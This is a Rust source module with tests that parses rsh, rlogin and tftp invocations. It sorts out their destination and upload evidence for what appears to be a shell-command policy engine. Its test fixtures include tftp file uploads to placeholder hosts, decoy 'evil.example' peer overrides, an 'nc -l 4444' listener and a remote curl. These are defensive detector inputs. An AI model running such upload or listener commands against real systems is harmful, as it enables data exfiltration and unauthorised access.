//! Bounded client grammars. Unsupported service or peer selection stays unresolved.

use super::{
    ConnectAccumulator, ConnectTarget, InvocationArg, Value, destination_port, flag_value,
    observe_unresolved, set_target_with_evidence,
};

#[derive(Clone, Copy)]
pub(super) enum RemoteClient {
    Shell,
    Login,
}

#[derive(Clone, Copy)]
enum OptionAction {
    Switch,
    ShellOnlySwitch,
    Value,
    Cleartext,
    UnsupportedValue,
    Exit,
}

impl RemoteClient {
    fn short_option(self, flag: char) -> Option<OptionAction> {
        match flag {
            '4' | '6' | '8' | 'd' => Some(OptionAction::Switch),
            'E' if matches!(self, Self::Login) => Some(OptionAction::Switch),
            'n' if matches!(self, Self::Shell) => Some(OptionAction::ShellOnlySwitch),
            'l' | 'e' => Some(OptionAction::Value),
            'K' => Some(OptionAction::Cleartext),
            'k' => Some(OptionAction::UnsupportedValue),
            'V' => Some(OptionAction::Exit),
            _ => None,
        }
    }

    fn long_option(self, flag: &str) -> Option<OptionAction> {
        match flag {
            "ipv4" | "ipv6" | "8-bit" | "debug" => Some(OptionAction::Switch),
            "no-escape" if matches!(self, Self::Login) => Some(OptionAction::Switch),
            "no-input" if matches!(self, Self::Shell) => Some(OptionAction::ShellOnlySwitch),
            "user" | "escape" => Some(OptionAction::Value),
            "kerberos" => Some(OptionAction::Cleartext),
            "realm" => Some(OptionAction::UnsupportedValue),
            "help" | "usage" | "version" => Some(OptionAction::Exit),
            _ => None,
        }
    }
}

pub(super) fn observe_remote(
    args: &[InvocationArg],
    acc: &mut ConnectAccumulator,
    client: RemoteClient,
) {
    let mut cleartext = false;
    let mut login_compatible = true;
    let mut ambiguous = false;
    let mut host = None;
    let mut tail = &[][..];
    let mut i = 0;
    let mut end_options = false;
    while i < args.len() {
        let InvocationArg::Literal(tok) = &args[i] else {
            ambiguous = true;
            i += 1;
            continue;
        };
        ambiguous |= expansion_sensitive(tok);
        if !end_options && tok == "--" {
            end_options = true;
            i += 1;
        } else if !end_options && tok.starts_with('-') && tok.len() > 1 {
            i += 1;
            let options: Vec<(Option<OptionAction>, Option<String>)> =
                if let Some(long) = tok.strip_prefix("--") {
                    let (name, attached) = match long.split_once('=') {
                        Some((name, value)) => (name, Some(value.to_string())),
                        None => (long, None),
                    };
                    vec![(client.long_option(name), attached)]
                } else {
                    let flags: Vec<_> = tok[1..].chars().collect();
                    let mut options = Vec::new();
                    for (index, flag) in flags.iter().enumerate() {
                        let action = client.short_option(*flag);
                        if matches!(
                            action,
                            Some(OptionAction::Value | OptionAction::UnsupportedValue)
                        ) {
                            let attached: String = flags[index + 1..].iter().collect();
                            options.push((action, (!attached.is_empty()).then_some(attached)));
                            break;
                        }
                        options.push((action, None));
                    }
                    options
                };
            for (action, attached) in options {
                match action {
                    Some(OptionAction::Switch) if attached.is_none() => {}
                    Some(OptionAction::ShellOnlySwitch) if attached.is_none() => {
                        login_compatible = false
                    }
                    Some(OptionAction::Cleartext) if attached.is_none() => cleartext = true,
                    Some(OptionAction::Value | OptionAction::UnsupportedValue) => {
                        let value = match attached {
                            Some(value) => Value::Literal(value),
                            None => flag_value(String::new(), args, &mut i),
                        };
                        ambiguous |= !matches!(value, Value::Literal(value) if !value.is_empty() && !expansion_sensitive(&value))
                            || matches!(action, Some(OptionAction::UnsupportedValue));
                    }
                    Some(OptionAction::Exit) if attached.is_none() && !ambiguous => return,
                    _ => ambiguous = true,
                }
            }
        } else {
            host = literal_host(tok, true);
            ambiguous |= host.is_none();
            tail = &args[i + 1..];
            break;
        }
    }
    if host.is_none() && !ambiguous {
        return;
    }
    // Options are accepted only before the host. GNU rsh stops there, and
    // rlogin's post-host permutation depends on its runtime environment.
    let remote_exec = matches!(client, RemoteClient::Shell) && !tail.is_empty();
    ambiguous |= !remote_exec && !login_compatible;
    ambiguous |= matches!(client, RemoteClient::Login) && !tail.is_empty();
    // An entirely dynamic command tail can vanish after word splitting, changing
    // rsh's service to rlogin. A literal argv operand establishes remote execution.
    ambiguous |= remote_exec
        && !tail
            .iter()
            .any(|arg| matches!(arg, InvocationArg::Literal(value) if !expansion_sensitive(value)));
    if ambiguous || !cleartext {
        observe_unresolved(acc);
        return;
    }
    let (scheme, port) = if remote_exec {
        ("rsh", 514)
    } else {
        ("rlogin", 513)
    };
    set_target_with_evidence(
        acc,
        ConnectTarget {
            scheme: scheme.to_string(),
            default_port: Some(port),
            host: host.expect("a resolved client has a literal host"),
            port,
            is_remote_exec: remote_exec,
            forward: None,
        },
        remote_exec,
    );
}

pub(super) fn observe_tftp(args: &[InvocationArg], acc: &mut ConnectAccumulator) {
    let mut operands = Vec::new();
    let mut ambiguous = false;
    let mut command = None;
    let mut i = 0;
    while i < args.len() {
        let InvocationArg::Literal(tok) = &args[i] else {
            ambiguous = true;
            i += 1;
            continue;
        };
        i += 1;
        if tok == "-c" {
            command = Some(&args[i..]);
            break;
        }
        if matches!(tok.as_str(), "-V" | "-h" | "--help" | "--version") && !ambiguous {
            return;
        }
        if tok == "-m" {
            ambiguous |= !matches!(flag_value(String::new(), args, &mut i), Value::Literal(mode) if matches!(mode.as_str(), "ascii" | "netascii" | "binary" | "octet"));
        } else if let Some(flags) = tok.strip_prefix('-') {
            // -l is a literal toggle in tftp-hpa but consumes a local filename
            // in BusyBox. Accept only switches with agreeing peer semantics.
            ambiguous |=
                flags.is_empty() || !flags.chars().all(|flag| matches!(flag, '4' | '6' | 'v'));
        } else {
            operands.push(tok.as_str());
        }
    }
    if operands.is_empty() && command.is_none() && !ambiguous {
        return;
    }
    let host = operands.first().and_then(|tok| literal_host(tok, false));
    let port = match operands.as_slice() {
        [_] => Some(69),
        [_, port] if port.bytes().all(|byte| byte.is_ascii_digit()) => {
            port.parse::<i64>().ok().and_then(destination_port)
        }
        _ => None,
    };
    // A second filename can be a remote name in tftp-hpa and a port in
    // BusyBox compatibility mode. A colon can override the peer in tftp-hpa.
    let operation = match command {
        Some(
            [
                InvocationArg::Literal(operation),
                InvocationArg::Literal(file),
            ],
        ) if matches!(operation.as_str(), "get" | "put")
            && !file.is_empty()
            && !file.starts_with('-')
            && !file.contains(':')
            && !expansion_sensitive(file) =>
        {
            Some(operation.as_str())
        }
        _ => None,
    };
    match (ambiguous, host, port, operation) {
        (false, Some(host), Some(port), Some(operation)) => set_target_with_evidence(
            acc,
            ConnectTarget {
                scheme: "tftp".to_string(),
                default_port: Some(69),
                host,
                port,
                is_remote_exec: false,
                forward: None,
            },
            operation == "put",
        ),
        _ => observe_unresolved(acc),
    }
}

fn literal_host(token: &str, allow_user: bool) -> Option<String> {
    if expansion_sensitive(token) {
        return None;
    }
    let token = if let Some((user, host)) = token.split_once('@') {
        if !allow_user || user.is_empty() || host.contains('@') {
            return None;
        }
        host
    } else {
        token
    };
    if token.contains(':') {
        token.parse::<std::net::Ipv6Addr>().ok()?;
        return Some(format!("[{}]", token.to_ascii_lowercase()));
    }
    (!token.is_empty()
        && !token.starts_with('-')
        && token
            .bytes()
            .all(|byte| byte.is_ascii_alphanumeric() || matches!(byte, b'.' | b'-' | b'_')))
    .then(|| token.to_ascii_lowercase())
}

// The shell view has already erased quoting. A Literal containing these bytes
// can still expand into zero or several argv words, or a different host/path.
fn expansion_sensitive(token: &str) -> bool {
    token.contains(['*', '?', '[', ']', '{', '}', '~'])
}

#[cfg(test)]
mod tests {
    use crate::parse::analyze_shell_command;

    fn destination(command: &str) -> serde_json::Value {
        analyze_shell_command(command).destination.to_cedar_json()
    }

    #[test]
    fn cleartext_remote_client_grammars_resolve_the_selected_service() {
        for (command, uri, port, remote_exec) in [
            (
                "rsh -K Host.Example uptime",
                "rsh://host.example",
                514,
                true,
            ),
            (
                "rsh -nK -lalice host.example uptime -a",
                "rsh://host.example",
                514,
                true,
            ),
            (
                "rsh --kerberos --user=alice host.example uptime",
                "rsh://host.example",
                514,
                true,
            ),
            (
                "rsh -K -- alice@host.example uptime $ARGS",
                "rsh://host.example",
                514,
                true,
            ),
            ("rsh -K host.example", "rlogin://host.example", 513, false),
            (
                "rlogin -K host.example",
                "rlogin://host.example",
                513,
                false,
            ),
            (
                "rlogin -8EK -e X -l alice host.example",
                "rlogin://host.example",
                513,
                false,
            ),
            (
                "rlogin --kerberos --user alice host.example",
                "rlogin://host.example",
                513,
                false,
            ),
            (
                "rsh -K 2001:DB8::1 uptime",
                "rsh://[2001:db8::1]",
                514,
                true,
            ),
            (
                "rlogin -K 2001:DB8::1",
                "rlogin://[2001:db8::1]",
                513,
                false,
            ),
            (
                "sudo /usr/bin/rsh -K host.example uptime",
                "rsh://host.example",
                514,
                true,
            ),
        ] {
            let analysis = analyze_shell_command(command);
            assert_eq!(
                analysis.destination.to_cedar_json(),
                serde_json::json!({
                    "ok": true, "client_seen": true, "uri": uri, "data_outbound": remote_exec,
                }),
                "{command}"
            );
            let connect = analysis.connect.to_cedar_json();
            assert_eq!(connect["ok"], true, "{command}");
            assert_eq!(connect["port"], port, "{command}");
            assert_eq!(connect["is_remote_exec"], remote_exec, "{command}");
            assert_eq!(connect["is_tunnel"], false, "{command}");
        }
    }

    #[test]
    fn remote_client_ambiguity_never_resolves_a_decoy() {
        for command in [
            "rsh host.example uptime",
            "rsh -?",
            "rlogin -?",
            "rsh -nK host.example",
            "rsh -K host.example /missing-*",
            "rsh -K host.example {a,b}",
            "rlogin -K [::1]",
            "rsh -K user*@host.example uptime",
            "rsh -K -l user* host.example uptime",
            "rsh host.example -K uptime",
            "rlogin host.example -K",
            "rlogin -K host.example 513",
            "rsh -K host.example $CMD",
            "rsh -K host.example \"$CMD\"",
            "rsh -K $HOST uptime",
            "rlogin -K \"$HOST\"",
            "rsh -K -l $USER host.example uptime",
            "rsh -K -l",
            "rlogin -K -e $ESC host.example",
            "rlogin -K -e '~' host.example",
            "rsh -K -k REALM host.example uptime",
            "rlogin -xK host.example",
            "rsh -EK host.example uptime",
            "rsh -K --user= host.example uptime",
            "rsh --kerberos= host.example uptime",
            "rsh -K --unknown approved.example evil.example uptime",
            "rlogin -K --escape=$ESC approved.example",
            "rlogin -K ftp://host.example",
            "rsh -K @host.example uptime",
        ] {
            assert_eq!(
                destination(command),
                serde_json::json!({
                    "ok": false, "client_seen": true, "uri": "", "data_outbound": false,
                }),
                "{command}"
            );
            let connect = analyze_shell_command(command).connect.to_cedar_json();
            assert_eq!(connect["host"], "", "{command}");
            assert_eq!(connect["port"], 0, "{command}");
        }
    }

    #[test]
    fn tftp_one_shot_grammar_resolves_service_and_upload_evidence() {
        for (command, uri, port, outbound) in [
            (
                "tftp Host.Example -c get file",
                "tftp://host.example",
                69,
                false,
            ),
            (
                "tftp host.example -c put file",
                "tftp://host.example",
                69,
                true,
            ),
            (
                "tftp -v -m binary host.example 69 -c put file",
                "tftp://host.example",
                69,
                true,
            ),
            (
                "tftp -4v host.example 1069 -c get file",
                "tftp://host.example:1069",
                1069,
                false,
            ),
            (
                "tftp host.example 1 -c put file",
                "tftp://host.example:1",
                1,
                true,
            ),
            (
                "tftp host.example 65535 -c get file",
                "tftp://host.example:65535",
                65535,
                false,
            ),
            (
                "tftp 2001:DB8::1 -c put file",
                "tftp://[2001:db8::1]",
                69,
                true,
            ),
            (
                "sudo tftp host.example -c put file",
                "tftp://host.example",
                69,
                true,
            ),
        ] {
            let analysis = analyze_shell_command(command);
            assert_eq!(
                analysis.destination.to_cedar_json(),
                serde_json::json!({
                    "ok": true, "client_seen": true, "uri": uri, "data_outbound": outbound,
                }),
                "{command}"
            );
            let connect = analysis.connect.to_cedar_json();
            assert_eq!(connect["port"], port, "{command}");
            assert_eq!(connect["is_remote_exec"], false, "{command}");
            assert_eq!(connect["is_tunnel"], false, "{command}");
            assert_eq!(
                analysis.transfer.to_cedar_json()["transfer_client_seen"],
                false,
                "{command}"
            );
        }
    }

    #[test]
    fn tftp_ambiguous_dialects_and_peer_overrides_remain_unresolved() {
        for command in [
            "tftp host.example",
            "tftp host.example -c put *",
            "tftp host.example -c get {1,1069}",
            "tftp host.example -c put ~/file",
            "tftp [::1] -c get file",
            "tftp $HOST -c put file",
            "tftp host.example -c put $FILE",
            "tftp host.example -c get evil.example:file",
            "tftp host.example -c put file evil.example:remote",
            "tftp host.example -c put local 1069",
            "tftp -l approved.example 1069 -c put file",
            "tftp host.example -c get -v",
            "tftp host.example -c get",
            "tftp host.example -c pu file",
            "tftp host.example -vc put file",
            "tftp -m $MODE host.example -c put file",
            "tftp -m unknown host.example -c put file",
            "tftp -- host.example -c put file",
            "tftp host.example 0 -c put file",
            "tftp host.example 65536 -c put file",
            "tftp host.example service -c get file",
            "tftp -g -r file host.example",
            "tftp -i host.example get file",
            "tftp user@host.example -c put file",
        ] {
            assert_eq!(
                destination(command),
                serde_json::json!({
                    "ok": false, "client_seen": true, "uri": "", "data_outbound": false,
                }),
                "{command}"
            );
        }
    }

    #[test]
    fn legacy_client_local_commands_stay_absent() {
        for command in [
            "rsh",
            "rlogin",
            "tftp",
            "rsh --version",
            "rlogin --help",
            "tftp -V",
            "tftp --help",
            "tftp -m binary",
            "nc -l 4444",
        ] {
            assert_eq!(
                destination(command),
                serde_json::json!({
                    "ok": false, "client_seen": false, "uri": "", "data_outbound": false,
                }),
                "{command}"
            );
        }
    }

    #[test]
    fn known_tftp_upload_survives_completed_parse_ambiguity() {
        for command in [
            "tftp host.example -c put file && tftp other.example -c get file",
            "tftp other.example -c get file && tftp host.example -c put file",
            "tftp host.example -c put file && tftp $HOST -c get file",
            "tftp $HOST -c get file && tftp host.example -c put file",
            "bash -c 'tftp host.example -c put file' && tftp other.example -c get file",
        ] {
            assert_eq!(
                destination(command),
                serde_json::json!({
                    "ok": false, "client_seen": true, "uri": "", "data_outbound": true,
                }),
                "{command}"
            );
        }
        for command in [
            "tftp host.example -c put file && tftp host.example 69 -c get file",
            "tftp host.example -c get file && eval 'tftp host.example -c put file'",
        ] {
            assert_eq!(
                destination(command),
                serde_json::json!({
                    "ok": true, "client_seen": true, "uri": "tftp://host.example", "data_outbound": true,
                }),
                "{command}"
            );
        }
        for command in [
            "tftp host.example -c put file && (",
            "rsh -K host.example uptime && (",
        ] {
            assert_eq!(
                destination(command),
                serde_json::json!({
                    "ok": false, "client_seen": false, "uri": "", "data_outbound": false,
                }),
                "{command}"
            );
        }
    }

    #[test]
    fn remote_command_text_does_not_create_local_http_facts() {
        let analysis = analyze_shell_command("rsh -K host.example 'curl https://other.example'");
        assert_eq!(
            analysis.destination.to_cedar_json(),
            serde_json::json!({
                "ok": true, "client_seen": true, "uri": "rsh://host.example", "data_outbound": true,
            })
        );
        assert_eq!(analysis.egress.to_cedar_json()["egress_client_seen"], false);
    }
}
